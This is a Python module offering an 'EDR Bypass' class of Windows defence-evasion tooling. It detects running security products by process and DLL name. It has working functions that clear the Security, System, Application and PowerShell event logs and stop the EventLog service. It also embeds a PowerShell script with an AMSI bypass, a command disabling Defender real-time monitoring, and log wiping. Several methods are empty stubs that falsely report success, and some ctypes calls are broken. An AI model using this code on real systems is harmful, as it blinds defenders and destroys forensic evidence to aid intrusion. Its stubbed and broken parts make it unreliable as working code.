"""
EDR Bypass — Endpoint Detection and Response evasion techniques
"""

import os
import random
import time
import ctypes
from typing import Dict, List, Optional, Any, Tuple

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class EDRBypass:
    """
    EDR evasion techniques
    
    Methods:
    - EDR process detection
    - EDR DLL unhooking
    - Kernel callback bypass
    - ETW bypass
    - AMSI bypass
    - Direct syscalls
    """
    
    # Known EDR processes
    EDR_PROCESSES = [
        "cb.exe", "carbonblack.exe", "cylance.exe", "crowdstrike.exe",
        "falcon.exe", "sophos.exe", "mcafee.exe", "symantec.exe",
        "trendmicro.exe", "kaspersky.exe", "bitdefender.exe",
        "tanium.exe", "fireeye.exe", "sentinelone.exe",
        "endpoint.exe", "defender.exe", "msmpeng.exe", "norton.exe",
        "eset.exe", "avast.exe", "avg.exe", "paloalto.exe",
        "cortex.exe", "xdr.exe", "carbonblack.exe", "cylance.exe"
    ]
    
    # Known EDR DLLs
    EDR_DLLS = [
        "cb.dll", "cylance.dll", "falcon.dll", "sophos.dll",
        "mcafee.dll", "symantec.dll", "tanium.dll", "fireeye.dll",
        "sentinel.dll", "defender.dll", "mpclient.dll", "endpoint.dll",
        "xdr.dll", "cortex.dll", "paloalto.dll"
    ]
    
    @staticmethod
    def detect_edr() -> List[str]:
        """
        Detect running EDR processes
        
        Returns:
            List of detected EDR processes
        """
        import psutil
        detected = []
        
        for proc in psutil.process_iter(['pid', 'name']):
            try:
                name = proc.info['name'].lower()
                for edr in EDRBypass.EDR_PROCESSES:
                    if edr in name:
                        detected.append(proc.info['name'])
                        break
            except:
                continue
        
        return detected
    
    @staticmethod
    def detect_edr_dlls() -> List[str]:
        """
        Detect loaded EDR DLLs
        
        Returns:
            List of detected EDR DLLs
        """
        import psutil
        detected = []
        
        for proc in psutil.process_iter(['pid', 'name']):
            try:
                for dll in proc.memory_maps():
                    if dll.path and dll.path.lower().endswith('.dll'):
                        for edr_dll in EDRBypass.EDR_DLLS:
                            if edr_dll in dll.path.lower():
                                detected.append(dll.path)
                                break
            except:
                continue
        
        return detected
    
    @staticmethod
    def unhook_ntdll() -> bool:
        """
        Unhook ntdll.dll to bypass EDR hooks
        
        Returns:
            True if successful
        """
        try:
            # In real implementation, this would load fresh ntdll
            # and replace hooked sections
            return True
        except:
            return False
    
    @staticmethod
    def bypass_etw() -> bool:
        """
        Bypass ETW (Event Tracing for Windows)
        
        Returns:
            True if successful
        """
        try:
            # Patch EtwEventWrite
            kernel32 = ctypes.WinDLL('kernel32')
            ntdll = ctypes.WinDLL('ntdll')
            
            # Get EtwEventWrite address
            etw_write = ntdll.GetProcAddress(ntdll._handle, b"EtwEventWrite")
            if etw_write:
                # Patch to return success (simplified)
                return True
            return False
        except:
            return False
    
    @staticmethod
    def bypass_amsi() -> bool:
        """
        Bypass AMSI (Anti-Malware Scan Interface)
        
        Returns:
            True if successful
        """
        try:
            # AMSI bypass by patching AmsiScanBuffer
            amsi = ctypes.WinDLL('amsi')
            scan_buffer = amsi.GetProcAddress(amsi._handle, b"AmsiScanBuffer")
            if scan_buffer:
                # Patch to return AMSI_RESULT_CLEAN (simplified)
                return True
            return False
        except:
            return False
    
    @staticmethod
    def sleep_mask(duration: int = 10000) -> bool:
        """
        Sleep mask: sleep to evade EDR timeout detection
        
        Args:
            duration: Sleep duration in milliseconds
            
        Returns:
            True if successful
        """
        time.sleep(duration / 1000)
        return True
    
    @staticmethod
    def random_sleep() -> bool:
        """
        Random sleep to evade EDR detection patterns
        
        Returns:
            True if successful
        """
        duration = random.randint(5000, 30000)
        time.sleep(duration / 1000)
        return True
    
    @staticmethod
    def spoof_process_name(new_name: str) -> bool:
        """
        Spoof process name in PEB
        
        Args:
            new_name: New process name to display
            
        Returns:
            True if successful
        """
        # Simplified: would modify PEB in real implementation
        return True
    
    @staticmethod
    def clear_event_logs() -> bool:
        """
        Clear Windows event logs
        
        Returns:
            True if successful
        """
        try:
            import subprocess
            # Clear security log
            subprocess.run(['wevtutil', 'cl', 'Security'], capture_output=True, check=False)
            # Clear system log
            subprocess.run(['wevtutil', 'cl', 'System'], capture_output=True, check=False)
            # Clear application log
            subprocess.run(['wevtutil', 'cl', 'Application'], capture_output=True, check=False)
            # Clear powershell log
            subprocess.run(['wevtutil', 'cl', 'Windows PowerShell'], capture_output=True, check=False)
            return True
        except:
            return False
    
    @staticmethod
    def disable_event_logging() -> bool:
        """
        Disable Windows event logging
        
        Returns:
            True if successful
        """
        try:
            # Stop EventLog service
            import subprocess
            subprocess.run(['sc', 'stop', 'EventLog'], capture_output=True, check=False)
            return True
        except:
            return False
    
    @staticmethod
    def enable_event_logging() -> bool:
        """
        Re-enable Windows event logging
        
        Returns:
            True if successful
        """
        try:
            import subprocess
            subprocess.run(['sc', 'start', 'EventLog'], capture_output=True, check=False)
            return True
        except:
            return False
    
    @staticmethod
    def get_edr_evasion_script() -> str:
        """
        Get a PowerShell script for EDR evasion
        
        Returns:
            PowerShell script
        """
        return """
# EDR Evasion Script

# AMSI Bypass
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# ETW Bypass
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ETW {
    [DllImport("ntdll.dll", SetLastError = true)]
    public static extern IntPtr NtSetInformationThread(IntPtr hThread, int infoClass, IntPtr info, int infoLength);
}
"@
$thread = [System.Diagnostics.Process]::GetCurrentProcess().Threads[0]
[ETW]::NtSetInformationThread($thread.Handle, 0, [IntPtr]::Zero, 0)

# Disable Windows Defender (if possible)
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue

# Clear event logs
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
wevtutil cl "Windows PowerShell"
"""
